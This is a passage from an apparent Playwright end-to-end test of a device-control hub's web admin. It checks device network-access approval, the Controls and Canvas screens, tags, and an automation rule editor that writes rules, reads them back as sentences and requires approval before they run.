        await place("Home"); await owner.wait_for_selector("#needs:not([hidden]) .need")
        home = await owner.locator("#home").inner_text() + await owner.locator("#needs").inner_text()
        check("Home says something needs you, and what", "1 item needs attention" in home and f"Spare lamp requests network access: connect to 127.0.0.1:{lamp_port} (this computer)" in home, home)
        check("with the store's advice beside it", "Not recommended by store reviewers" in home, home)
        check("something the store advises against cannot be allowed with one tap", await owner.locator("#needs").get_by_role("button", name="Allow").count() == 0 and await owner.locator("#needs").get_by_role("button", name="Review").count() == 1)
        if shots: await owner.screenshot(path=f"{shots}/6a-home-needs-you.png", full_page=True)
        await owner.locator("#needs a.open").click()
        check("and it leads to the device itself", "/admin/devices/" in owner.url and await owner.locator("#deviceTop h2").inner_text() == "Spare lamp", owner.url)
        spare = owner.locator("#drivers")
        asked = await owner.locator("#deviceReach").inner_text()
        check("the question says what it wants in plain words", f"Connect to 127.0.0.1:{lamp_port} (this computer)" in asked, asked)
        check("and warns when it is not the ordinary case", "only if you know what is listening there" in asked)
        check("and shows what the store's reviewers advise", "Not recommended by store reviewers" in asked and "run on the hub's own computer yourself" in asked, asked)
        box = owner.locator("#deviceReach .askBox")
        check("nothing unusual is checked for you", not await box.is_checked())
        await box.check()
        if shots: await owner.screenshot(path=f"{shots}/6b-asks.png", full_page=True)
        await owner.wait_for_timeout(4500)
        check("a checked box is not drawn over either, while the page keeps itself current", await box.is_checked())
        await owner.locator("#deviceReach").get_by_role("button", name="Allow selected").click(); await act()
        await spare.locator("#deviceStatus.ok").wait_for(timeout=15000)
        check("what was allowed is listed, with a way to take it away", await owner.locator("#deviceReach .grant").count() == 1 and await owner.locator("#deviceReach").get_by_role("button", name="Revoke").count() == 1)
        check("once allowed, it connects", "Connected" in await spare.inner_text())
        # Locking ends the few minutes at once: the next change asks again.
        await owner.click("#lockNow"); await owner.wait_for_selector("#lockbar", state="hidden")
        check("locking hides the unlocked notice", not await owner.locator("#lockbar").is_visible())
        await spare.get_by_role("button", name="Remove").click()
        check("and after locking, a change asks for the PIN again", await owner.locator("#confirm").count() == 1)
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => ![...document.querySelectorAll('#drivers h3')].some((h) => h.textContent === 'Spare lamp')")
        check("a device can be removed from the page", True)

        await owner.goto(base + "/s/controls"); await owner.wait_for_timeout(1500)
        cf = next((f for f in owner.frames if "/screens/controls/" in f.url), None)
        first_rows = await cf.locator(".card", has=cf.locator("h2", has_text="Stage lamp")).locator(".row").all_inner_texts()
        check("Controls shows a device's ready-made buttons before everything else", "Levels: Full brightness" in first_rows[0] and "Power: Lamp on" in " ".join(first_rows[:4]), str(first_rows[:5]))
        on = cf.locator(".row", has_text="generic/action/on")
        await on.get_by_role("button", name="Run").click()
        reading = cf.locator(".row", has_text="generic/reading/power").locator(".value")
        for _ in range(40):
            if (await reading.inner_text()).strip() == "on": break
            await owner.wait_for_timeout(100)
        check("the device added a minute ago can be used from Controls", (await reading.inner_text()).strip() == "on", await reading.inner_text())
        pair_row = cf.locator(".row", has_text="generic/action/pair")
        check("an action whose only option is a note is a plain button", await pair_row.get_by_role("button", name="Run").count() == 1 and await pair_row.get_by_role("button", name="Run…").count() == 0, await pair_row.inner_text())
        level_row = cf.locator(".row", has_text="generic/action/level")
        await level_row.get_by_role("button", name="Run…").click()
        check("a note among an action's options is read, not filled in", "Full is 100." in await level_row.locator(".opts .note").inner_text() and await level_row.locator(".opts input").count() == 1, await level_row.locator(".opts").inner_text())
        if shots: await owner.screenshot(path=f"{shots}/8-controls-lamp.png", full_page=True)

        # --- Canvas: screens put together from JSON, by a person or by whoever can write a file ---
        import re
        everything = await (await owner_ctx.request.get(base + "/admin/api/all")).json()
        lamp_id = next(d["id"] for d in everything["drivers"] if d["name"] == "Stage lamp")
        given = await admin("/admin/api/screen/connections", {"id": "canvas", "drivers": ["sim-console", "sim-switch", lamp_id], "confirm": OWNER_PIN})
        check("Canvas can be given any kind of device", given.get("ok") is True, json.dumps(given))
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#shelf .item", has_text="Stage lamp").wait_for(timeout=10000)
        offered = await cv.locator("#shelf .item b").all_inner_texts()
        check("with no canvas yet, Canvas offers ones to start from, for the devices it was given", offered == ["Blank canvas", "My monitor mix", "Channel strips", "Input meters", "Power and lights", "Stage lamp"], str(offered))
        if shots: await owner.screenshot(path=f"{shots}/10-canvas-start.png")
        await cv.locator("#shelf .item", has_text="Stage lamp").get_by_role("button", name="Add").click()
        await cv.locator("#pages button").first.wait_for(timeout=8000)
        tabs = await cv.locator("#pages button").all_inner_texts()
        check("a device's ready-made buttons become a canvas, a page for each group", tabs == ["Levels", "Power"] and await cv.locator("#name").inner_text() == "Stage lamp", str(tabs))
        await cv.locator("#board button.piece", has_text="Full brightness").wait_for(timeout=8000)
        check("its buttons take their words from the device", await cv.locator("#board button.piece").all_inner_texts() == ["Full brightness", "Half brightness"], str(await cv.locator("#board button.piece").all_inner_texts()))
        await cv.locator("#pages button", has_text="Power").click()
        await cv.locator("#board button.piece", has_text="Lamp off").click()
        for _ in range(40):
            if (await state(lamp_id)).get("generic/reading/power") == "off": break
            await owner.wait_for_timeout(100)
        await cv.locator("#board button.piece", has_text="Lamp on").click()
        for _ in range(40):
            if (await state(lamp_id)).get("generic/reading/power") == "on": break
            await owner.wait_for_timeout(100)
        check("pressing one does what the device's author set it up to do", (await state(lamp_id)).get("generic/reading/power") == "on", json.dumps(await state(lamp_id))[:200])

        # Canvases written straight into the config folder, the way an agent would write them.
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#secConfig:not([hidden]) #configTrust")

        # Tags: values the hub holds itself, made on the Settings page.
        await owner.click("#newTag"); await owner.fill("#tagTitle", "Service live")
        check("a tag's ID follows its name", await owner.input_value("#tagName") == "service-live", await owner.input_value("#tagName"))
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_selector("#tags .item")
        listed = await owner.locator("#tags").inner_text()
        check("a tag made on the Settings page is listed with what it holds", "Flag, now Off" in listed and "tag/flag/service-live" in listed, listed)
        await owner.click("#newTag"); await owner.fill("#tagTitle", "Phase"); await owner.select_option("#tagKind", "choice")
        await owner.fill("#tagOptions", "closed, music, message")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_selector("#tags .item:nth-child(2)")
        listed = await owner.locator("#tags").inner_text()
        check("a choice starts at the first of its options", "Choice, now closed" in listed, listed)
        if shots: await owner.locator("#secTags").screenshot(path=os.path.join(shots, "tags.png"))

        # Automations: a rule is written, read back as a sentence, approved, turned on, and then acts by itself.
        await place("Automations"); await owner.wait_for_selector("#autoPause")
        tabs = await owner.evaluate("() => [...document.querySelectorAll('#places a')].map((a) => { const r = a.getBoundingClientRect(); return r.left >= 0 && r.right <= innerWidth + 0.5 && a.scrollWidth <= a.clientWidth + 1; })")
        check("all six places fit across a phone, none cut off", len(tabs) == 6 and all(tabs), str(tabs))
        # A rule is written on a page of its own, as a form. Every blank is filled from what the hub has.
        await owner.set_viewport_size({"width": 1280, "height": 900})
        await owner.click("#newAutomation"); await owner.wait_for_selector("#ruleName")
        check("a new automation is written on a page of its own, part of Automations", await places_shown() == ["automations/edit"] and owner.url.endswith("/admin/automations/new"), owner.url)
        # As JSON, a word the hub does not know is said as it is typed, before anything is saved.
        await owner.click("#ruleFlip")
        await owner.fill("#ruleText", '{"kind": "automation", "name": "Go live", "when": [{"key": "tag/choice/phase", "rise_past": 1}], "do": [{"key": "tag/flag/service-live", "value": true}]}')
        await owner.locator("#ruleProblems", has_text="rise_past").wait_for(timeout=8000)
        check("a rule with a word the hub does not know is refused where it was typed, with the word", "unknown field" in await owner.locator("#ruleProblems").inner_text())
        await owner.fill("#ruleText", '{"kind": "automation", "name": "", "when": [], "do": []}')
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        await owner.fill("#ruleName", "Go live")
        check("a rule's ID follows its name", await owner.input_value("#ruleId") == "go-live", await owner.input_value("#ruleId"))
        async def add_row(part, kind):
            await part.locator("button.rule-add").click()
            await part.locator(f".rule-menu button[data-kind='{kind}']").click()
        async def seek(find):
            # The list is drawn again a moment after typing stops. A row pressed before that is a row that is
            # about to be thrown away, and under load the press can land on nothing.
            await owner.fill("#pickFind", find)
            await owner.wait_for_function("f => document.querySelector('#pickList')?.dataset.for === f", arg=find)
        async def pick(row, find, text, nth=0):
            await row.locator("button.rule-value").nth(nth).click()
            await seek(find)
            await owner.locator("#pickList button", has_text=text).first.click()
            await owner.wait_for_selector("#dlg:not([open])", state="attached")
        parts = owner.locator("#ruleForm .rule-part")
        when, do = parts.nth(0), parts.nth(2)
        await add_row(when, "value")
        trigger = when.locator(".rule-row").first
        check("a new row asks for its value before anything else", await trigger.locator("button.rule-value").inner_text() == "Choose value")
        await trigger.locator("button.rule-value").click(); await owner.wait_for_selector("#pickFind")
        await owner.locator("#pickList button").first.wait_for(timeout=8000)
        check("the list to choose from says how much there is and how to narrow it", "Search to narrow." in await owner.locator("#pickNote").inner_text() and await owner.locator("#dlgOk").is_hidden())
        if shots: await owner.screenshot(path=f"{shots}/9b-automation-pick.png")
        await seek("phase"); await owner.locator("#pickList button", has_text="Phase").first.click()
        await owner.wait_for_selector("#dlg:not([open])", state="attached")
        offered = await trigger.locator("select").nth(1).locator("option").all_text_contents()
        check("a value chosen from the list shapes its row: a choice offers its own options, and no marks to pass", await trigger.locator("button.rule-value").inner_text() == "Phase" and "music" in offered and await trigger.locator("select").nth(0).locator("option").all_text_contents() == ["becomes", "changes"], str(offered))
        await trigger.locator("select").nth(1).select_option("music")
        await add_row(do, "set")
        await pick(do.locator(".rule-row").nth(0), "service live", "Service live")
        check("a flag is set to On or Off, and starts as On", await do.locator(".rule-row").nth(0).locator("select").input_value() == "true")
        await add_row(do, "change")
        change = do.locator(".rule-row").nth(1)
        await change.locator("button.rule-value").click(); await owner.wait_for_selector("#pickFind")
        await seek(LEVEL); await owner.locator("#pickList button", has_text=LEVEL).first.click()
        await owner.wait_for_selector("#dlg:not([open])", state="attached")
        check("a device's value is named by what it is and which one", await change.locator("button.rule-value").inner_text() == "Send level (input 1, bus 1)", await change.locator("button.rule-value").inner_text())
        await change.get_by_label("Amount").fill("2"); await change.get_by_label("Max").fill("0")
        await owner.locator("#ruleForm summary").click(); await owner.fill("#ruleGroup", "sound")
        await owner.locator("#ruleSentence", has_text="(at most 0)").wait_for(timeout=8000)
        said = await owner.locator("#ruleSentence").inner_text()
        check("what the rule would do is said in words as it is written", said.startswith('When Phase becomes "music": set Service live to on, then add 2 to Send level (input 1, bus 1) on Simulated board'), said)
        rows = await owner.evaluate("() => [...document.querySelectorAll('#ruleForm .rule-row')].map((r) => r.getBoundingClientRect().height)")
        check("on a computer's screen each row is one line", len(rows) == 3 and max(rows) < 70, str(rows))
        if shots:
            await owner.set_viewport_size({"width": 1280, "height": 1500}); await owner.evaluate("() => scrollTo(0, 0)")
            await owner.screenshot(path=f"{shots}/9b-automation-editor.png")
        await owner.set_viewport_size({"width": 390, "height": 844})
        if shots: await owner.screenshot(path=f"{shots}/9b-automation-editor-phone.png", full_page=True)
        await owner.click("#ruleSave")
        await owner.wait_for_selector("#autoProposed .item")
        told = await owner.locator("#autoProposed").inner_text()
        check("a saved rule waits for approval, said as a sentence with what it can set", 'When Phase becomes "music": set Service live to on, then add 2 to' in told and "Can set: Service live," in told and "(at most 0)" in told, told)
        check("until it is approved nothing is on", "0 enabled" in await owner.locator("#autoStatus").inner_text() and await owner.locator("#autoRules .item").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/9c-automation-proposed.png", full_page=True)
        await owner.locator("#autoProposed button", has_text="Approve").click(); await confirm()
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#autoRules .chip", has_text="Disabled").wait_for(timeout=8000)
        check("approved, it is the hub's and off", await owner.locator("#autoProposed .item").count() == 0)
        # Edited, it opens in the same form with every row as it was written.
        await owner.locator("#autoRules button", has_text="Edit").click(); await owner.wait_for_selector("#ruleType")
        shown = [await owner.input_value("#ruleName"), await owner.locator("#ruleTitle").inner_text(), await owner.locator("#ruleForm .rule-row").count(), await owner.locator("#ruleId").count(), await owner.locator("#ruleForm .rule-row button.rule-value").all_inner_texts()]
        check("an approved rule opens in the form as it was written, and its ID is not offered to change", shown == ["Go live", "Edit automation", 3, 0, ["Phase", "Service live", "Send level (input 1, bus 1)"]] and owner.url.endswith("/admin/automations/edit/go-live"), str(shown))
        await owner.click("#ruleCancel"); await owner.wait_for_selector("#autoRules .item")
        check("Cancel goes back to the list and changes nothing", await places_shown() == ["automations"] and await owner.locator("#autoProposed .item").count() == 0)
        # Every kind of row the form has, written by hand and read back as the document it makes.
        await owner.set_viewport_size({"width": 1280, "height": 900})
        await owner.click("#newAutomation"); await owner.wait_for_selector("#ruleName")
        await owner.fill("#ruleName", "Morning")
        parts = owner.locator("#ruleForm .rule-part")
        when, only, do = parts.nth(0), parts.nth(1), parts.nth(2)
        check("with no trigger, the form says how such a rule runs", "runs only from Run now" in await when.inner_text())
        await add_row(when, "at")
        await when.locator(".rule-row").nth(0).locator("button.chip", has_text="Sun").click()
        await add_row(when, "holds")
        held = when.locator(".rule-row").nth(1)
        await pick(held, "service live", "Service live")
        await held.get_by_label("For seconds").fill("5")
        await add_row(only, "value")
        cond = only.locator(".rule-row").nth(0)
        await pick(cond, LEVEL, LEVEL)
        await cond.get_by_label("Comparison").select_option(">"); await cond.get_by_label("Value").fill("-20")
        await add_row(only, "time")
        await only.get_by_label("How the conditions combine").select_option("any")
        await add_row(do, "wait"); await do.locator(".rule-row").nth(0).get_by_label("Seconds").fill("2")
        await add_row(do, "run")
        await do.locator(".rule-row").nth(1).locator("button.rule-value").click()
        await seek("go live"); await owner.locator("#pickList button", has_text="Run Go live").click()
        await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await add_row(do, "set")
        fade = do.locator(".rule-row").nth(2)
        await pick(fade, LEVEL, LEVEL)
        await fade.get_by_label("Value", exact=True).fill("-10"); await fade.get_by_label("Over seconds").fill("3")
        await fade.get_by_label("Move step up").click()
        await owner.locator("#ruleSentence", has_text="press Go live").wait_for(timeout=8000)
        said = await owner.locator("#ruleSentence").inner_text()
        check("its sentence names a schedule, a held condition, either-or conditions, a wait, a fade and another rule", said == "When the clock reaches 09:00 on Sunday, or when Service live is on for 5 seconds, if (Send level (input 1, bus 1) on Simulated board is above -20 or the time is from 08:00 to 12:00): wait 2 seconds, then fade Send level (input 1, bus 1) on Simulated board to -10 over 3 seconds, then press Go live.", said)
        check("a rule made of every kind of row has nothing wrong with it", await owner.locator("#ruleProblems .msg").count() == 0, await owner.locator("#ruleProblems").inner_text())
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        want = {"kind": "automation", "name": "Morning",
                "when": [{"at": "09:00", "days": ["sun"]}, {"holds": {"key": "tag/flag/service-live", "is": True}, "for": 5}],
                "do": [{"wait": 2}, {"key": LEVEL, "value": -10, "over": 3}, {"key": "automation/run/go-live"}],
                "if": {"any": [{"key": LEVEL, ">": -20}, {"time": {"from": "08:00", "to": "12:00"}}]}}
        check("the form writes the rule its rows say: a schedule, a condition held, any-of conditions, a wait, a fade and a run, in the order they were put", made == want, json.dumps(made))
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        # The rows not used above: a copy, a multiply, between, a value compared with another, and a stop condition.
        await add_row(do, "copy")
        await pick(do.locator(".rule-row").nth(3), LEVEL, LEVEL, 0)
        await pick(do.locator(".rule-row").nth(3), "console/input/2/bus/1/level", "console/input/2/bus/1/level", 1)
        await add_row(do, "change")
        await pick(do.locator(".rule-row").nth(4), LEVEL, LEVEL)
        await do.locator(".rule-row").nth(4).get_by_label("How it changes").select_option("multiply")
        await do.locator(".rule-row").nth(4).get_by_label("Amount").fill("0.5")
        await add_row(do, "toggle"); await pick(do.locator(".rule-row").nth(5), "service live", "Service live")
        await only.locator(".rule-row").nth(0).get_by_label("Comparison").select_option("between")
        await only.locator(".rule-row").nth(0).get_by_label("Low").fill("-30"); await only.locator(".rule-row").nth(0).get_by_label("High").fill("-5")
        await owner.locator("#ruleForm summary").click()
        stop = owner.locator("#ruleForm .rule-more")
        await add_row(stop, "value"); await pick(stop.locator(".rule-row").nth(0), "service live", "Service live")
        await stop.locator(".rule-row").nth(0).get_by_role("button", name="Use a value").click()
        await seek("pause all"); await owner.locator("#pickList button", has_text="Pause all automations").click()
        await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#ruleSentence", has_text="It stops if").wait_for(timeout=8000)
        clean = await owner.locator("#ruleProblems .msg").count() == 0
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        want["do"] += [{"key": LEVEL, "from": {"key": "console/input/2/bus/1/level"}}, {"key": LEVEL, "multiply": 0.5}, {"key": "tag/flag/service-live", "toggle": True}]
        want["if"]["any"][0] = {"key": LEVEL, "between": [-30, -5]}
        want["cancel_when"] = {"key": "tag/flag/service-live", "is": {"key": "automation/paused"}}
        check("and the rest: a copy, a multiply, a toggle, a range, a value compared with another value, and what stops a run", clean and made == want, json.dumps(made))
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        # The other two kinds of rule keep what the kinds share.
        await owner.click("#ruleType button[data-type='while']"); await owner.locator("#ruleType button[data-type='while'][aria-checked='true']").wait_for()
        titles = await owner.evaluate("() => [...document.querySelectorAll('#ruleForm .rule-part h3')].map((h) => h.firstChild.textContent)")
        # With nothing to do when the condition stops, that side is left out, and the rule has nothing wrong with it.
        await owner.locator("#ruleSentence", has_text="As soon as").wait_for(timeout=8000)
        fine = await owner.locator("#ruleProblems .msg").count() == 0
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        check("changed to run while a condition is true, it keeps its condition and its steps", titles == ["While", "When it becomes true", "When it stops being true"] and made.get("while") == want["if"] and made.get("do") == want["do"] and "otherwise" not in made and fine and made.get("cancel_when") == want["cancel_when"] and "when" not in made, json.dumps(made))
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        await owner.click("#ruleType button[data-type='follow']"); await owner.locator("#ruleType button[data-type='follow'][aria-checked='true']").wait_for()
        sync = owner.locator("#ruleForm .rule-part").nth(0)
        await pick(sync.locator(".rule-row").nth(0), LEVEL, LEVEL, 0)
        await pick(sync.locator(".rule-row").nth(0), "console/input/2/bus/1/level", "console/input/2/bus/1/level", 1)
        await owner.check("#ruleScale"); await sync.get_by_label("Target low").fill("-60"); await sync.get_by_label("Target high").fill("0")
        await sync.get_by_label("Max", exact=True).fill("-6")
        await owner.locator("#ruleSentence", has_text="follows").wait_for(timeout=8000)
        said = await owner.locator("#ruleSentence").inner_text()
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        check("changed to keep one value in sync with another, it is written as that", made == {"kind": "automation", "name": "Morning", "follow": {"key": "console/input/2/bus/1/level"}, "set": {"key": LEVEL}, "if": want["if"], "scale": {"in": [0, 100], "out": [-60, 0]}, "max": -6} and said.startswith("Send level (input 1, bus 1) on Simulated board follows Send level (input 2, bus 1) on Simulated board, scaled from 0 to 100 onto -60 to 0 (at most -6)"), json.dumps(made) + " " + said)
        # A link: several values kept equal, whichever is changed. Built in the form, saved, approved, and seen to work.
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        await owner.click("#ruleType button[data-type='link']"); await owner.locator("#ruleType button[data-type='link'][aria-checked='true']").wait_for()
        await owner.fill("#ruleName", "Pan link")
        linked = owner.locator("#ruleForm .rule-part").nth(0)
        check("a link starts with two blanks", await linked.locator(".rule-row").count() == 2)
        await pick(linked.locator(".rule-row").nth(0), "console/input/1/bus/1/pan", "console/input/1/bus/1/pan")
        await pick(linked.locator(".rule-row").nth(1), "console/input/2/bus/1/pan", "console/input/2/bus/1/pan")
        await linked.locator("button.rule-add").click()
        await seek("console/input/3/bus/1/pan"); await owner.locator("#pickList button", has_text="console/input/3/bus/1/pan").first.click()
        await owner.wait_for_selector("#dlg:not([open])", state="attached")
        # The summary is asked for again after each change: wait for the one that has all three in it.
        await owner.locator("#ruleSentence", has_text="input 3").wait_for(timeout=8000)
        said = await owner.locator("#ruleSentence").inner_text()
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        check("the form writes a link as one rule listing its values", made.get("link") == [{"key": f"console/input/{n}/bus/1/pan"} for n in (1, 2, 3)] and "follow" not in made and said.startswith("Send pan (input 1, bus 1) on Simulated board, Send pan (input 2, bus 1) on Simulated board and Send pan (input 3, bus 1) on Simulated board are linked: changing any one sets the others to match"), json.dumps(made) + " " + said)
        # One name for a range, and a link that keeps distances: both made in the form.
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        linked = owner.locator("#ruleForm .rule-part").nth(0)
        async def set_range(row, **parts):
            await row.get_by_role("button", name="Range").first.click()
            for name, text in parts.items(): await owner.fill(f"#range-{name}", text)
            await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await linked.locator(".rule-row").nth(2).locator(".rule-x").click()
        await linked.locator(".rule-row").nth(1).locator(".rule-x").click()
        await set_range(linked.locator(".rule-row").nth(0), input="1-8", bus="1, 2")
        await owner.locator("#ruleForm button.rule-range", has_text="16 values").wait_for(timeout=8000)
        shown = await linked.locator(".rule-row").nth(0).locator("button.rule-value").inner_text()
        await owner.check("#ruleRelative")
        await owner.locator("#ruleSentence", has_text="move together").wait_for(timeout=8000)
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        check("a range is made in the form: one name, said as its range, standing for sixteen values", shown == "Send pan (input 1 to 8, bus 1, 2)" and made.get("relative") is True and made.get("link")[0] == {"key": "console/input/{input}/bus/{bus}/pan", "range": {"input": {"from": 1, "to": 8}, "bus": [1, 2]}}, shown + " " + json.dumps(made))
        # Asked for something that is not a number, a span or a list, the range says so and changes nothing.
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
        await owner.locator("#ruleForm .rule-part").nth(0).get_by_role("button", name="Range").first.click()
        await owner.fill("#range-input", "one to eight"); await owner.click("#dlgOk")
        await owner.locator("#dlgMsg", has_text="Input: enter a number").wait_for(timeout=8000)
        check("a range that is not a number, a span or a list is refused in words", await owner.locator("#dlg[open]").count() == 1)
        await owner.click("#dlg button[value='cancel']")
        await owner.click("#ruleCancel"); await owner.wait_for_selector("#autoRules .item")

        # The steps that shape a run, made in the form: wait until, save, if and otherwise, at the same time, restore.
        await owner.click("#newAutomation"); await owner.wait_for_selector("#ruleName")
        await owner.fill("#ruleName", "Talk")
        do = owner.locator("#ruleForm .rule-part").nth(2)
        top = do.locator(":scope > .rule-list")
        await add_row(do, "until")
        await pick(top.locator(":scope > .rule-row").nth(0), "service live", "Service live")
        await top.locator(":scope > .rule-row").nth(0).get_by_label("Timeout seconds").fill("20")
        await top.locator(":scope > .rule-adder button.rule-add").click(); await top.locator(":scope > .rule-adder .rule-menu button[data-kind='save']").click()
        saved = top.locator(":scope > .rule-row").nth(1)
        await pick(saved, LEVEL, LEVEL); await set_range(saved, input="1-4")
        await top.locator(":scope > .rule-row").nth(1).get_by_label("Saved name").fill("before-talk")
        await top.locator(":scope > .rule-adder button.rule-add").click(); await top.locator(":scope > .rule-adder .rule-menu button[data-kind='if']").click()
        block = top.locator(":scope > .rule-block").nth(0)
        await pick(block.locator(":scope > .rule-row").nth(0), LEVEL, LEVEL)
        await block.locator(":scope > .rule-row").nth(0).get_by_label("Comparison").select_option(">")
        await block.locator(":scope > .rule-row").nth(0).get_by_label("Value").fill("-10")
        then, other = block.locator(":scope > .rule-nest").nth(0), block.locator(":scope > .rule-nest").nth(1)
        kinds = await then.locator(".rule-menu button").evaluate_all("(b) => b.map((x) => x.dataset.kind)")
        await then.locator("button.rule-add").click(); await then.locator(".rule-menu button[data-kind='set']").click()
        await pick(then.locator(".rule-row").nth(0), LEVEL, LEVEL); await set_range(then.locator(".rule-row").nth(0), input="1-4")
        await then.locator(".rule-row").nth(0).get_by_label("Value", exact=True).fill("-40")
        await other.locator("button.rule-add").click(); await other.locator(".rule-menu button[data-kind='together']").click()
        both = other.locator(".rule-block .rule-nest")
        for find in ("service live", "phase"):
            await both.locator("button.rule-add").click(); await both.locator(".rule-menu button[data-kind='set']").click()
            await pick(both.locator(".rule-row").last, find, "Service live" if find == "service live" else "Phase")
        await top.locator(":scope > .rule-adder button.rule-add").click(); await top.locator(":scope > .rule-adder .rule-menu button[data-kind='restore']").click()
        back = top.locator(":scope > .rule-row").nth(2)
        await pick(back, LEVEL, LEVEL); await set_range(back, input="1-4")
        await top.locator(":scope > .rule-row").nth(2).get_by_label("Saved name").fill("before-talk")
        await top.locator(":scope > .rule-row").nth(2).get_by_label("Over seconds").fill("2")
        await owner.locator("#ruleSentence", has_text="over 2 seconds").wait_for(timeout=8000)
        clean = await owner.locator("#ruleProblems .msg").count() == 0
        said = await owner.locator("#ruleSentence").inner_text()
        await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleText")
        made = json.loads(await owner.input_value("#ruleText"))
        levels = {"key": "console/input/{input}/bus/1/level", "range": {"input": {"from": 1, "to": 4}}}
        want = [{"wait_until": {"key": "tag/flag/service-live", "is": True}, "timeout": 20},
                {"save": [levels], "as": "before-talk"},
                {"if": {"key": LEVEL, ">": -10}, "then": [{**levels, "value": -40}],
                 "else": [{"together": [{"key": "tag/flag/service-live", "value": True}, {"key": "tag/choice/phase", "value": "closed"}]}]},
                {"restore": [levels], "saved_as": "before-talk", "over": 2}]
        check("the steps that shape a run are made in the form and written as the rule its rows say", clean and made.get("do") == want and "if" not in kinds and "until" in kinds, json.dumps(made.get("do")) + " " + str(kinds) + " " + said)
        check("and read back in one sentence", said == 'When it is run: wait until Service live is on (up to 20 seconds), then save Send level (input 1 to 4, bus 1) on Simulated board as "before-talk", then if Send level (input 1, bus 1) on Simulated board is above -10 (set Send level (input 1 to 4, bus 1) on Simulated board to -40) otherwise (at once: set Service live to on and set Phase to "closed"), then restore Send level (input 1 to 4, bus 1) on Simulated board from "before-talk" over 2 seconds.', said)
        if shots:
            await owner.click("#ruleFlip"); await owner.wait_for_selector("#ruleType")
            await owner.set_viewport_size({"width": 1280, "height": 1500}); await owner.evaluate("() => scrollTo(0, 0)")
            await owner.screenshot(path=f"{shots}/9c-automation-editor-steps.png")
        await owner.click("#ruleCancel"); await owner.wait_for_selector("#autoRules .item")
        await owner.set_viewport_size({"width": 390, "height": 844})
        # A rule with more in it than the form shows opens as JSON, whole.
        nested = {"kind": "automation", "name": "Nested", "if": {"not": {"key": "tag/flag/service-live", "is": True}}, "do": [{"key": "tag/flag/service-live", "value": True}]}
        await owner.evaluate("(rule) => fetch('/admin/api/automation/save', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify({id:'nested', rule})}).then(r => r.json())", nested)
        await owner.goto(base + "/admin/automations/edit/nested"); await owner.wait_for_selector("#ruleText")
        check("a rule the form cannot show opens as JSON, says why, and will not be turned into a form", json.loads(await owner.input_value("#ruleText")) == nested and "conditions inside conditions" in await owner.locator("#ruleMsg").inner_text() and await owner.locator("#ruleType").count() == 0)
        await owner.click("#ruleFlip")
        check("asked for the form, it says why not and stays as it is", "The form cannot show this rule" in await owner.locator("#ruleMsg").inner_text() and await owner.locator("#ruleText").count() == 1)
        await owner.goto(base + "/admin/automations/edit/no-such-rule"); await owner.locator("#ruleGone:not([hidden])").wait_for(timeout=8000)
        check("the address of a rule that is not there says so", await owner.locator("#ruleForm").is_hidden())
        await owner.goto(base + "/admin/automations"); await owner.wait_for_selector("#autoProposed .item")
        await owner.locator("#autoProposed button", has_text="Remove").click()
        await owner.locator("#autoProposed .item").wait_for(state="detached", timeout=8000)
        await owner.locator("#autoRules button", has_text="Enable").click()
        await owner.locator("#autoRules .chip", has_text="Enabled").first.wait_for(timeout=8000)
        check("turned on, the page says one is on", "1 enabled" in await owner.locator("#autoStatus").inner_text())
        before = (await state("sim-console")).get(LEVEL)
        r = await owner.evaluate("() => fetch('/admin/api/automation/live', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify({id:'go-live'})}).then(r => r.json())")
        check("its trigger is shown with what it reads now, and is not true yet", r.get("triggers") == [{"depth": 0, "words": 'Phase becomes "music"', "reads": '"closed"', "is": "false"}], json.dumps(r)[:300])
        await owner.locator("#autoRules button", has_text="Watch").click(); await owner.wait_for_selector("#ruleLive ol")
        if shots: await owner.screenshot(path=f"{shots}/9d-automation-watch.png")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#autoRules button", has_text="Run now").click()
        for _ in range(50):
            if (await state("sim-console")).get(LEVEL) == before + 2: break
            await owner.wait_for_timeout(100)
        check("run from the page, it does its steps on the real device", (await state("sim-console")).get(LEVEL) == before + 2, str((await state("sim-console")).get(LEVEL)))
        await owner.wait_for_selector("#autoRules .chip:has-text('Last ran')")
        await owner.click("#autoPause"); await owner.locator("#autoStatus", has_text="Paused").wait_for(timeout=8000)
        await owner.locator("#autoRules button", has_text="Run now").click()
        await owner.locator("#autoMsg", has_text="Automations are paused").wait_for(timeout=8000)
        check("paused, a rule that is run says it did not and why", (await state("sim-console")).get(LEVEL) == before + 2)
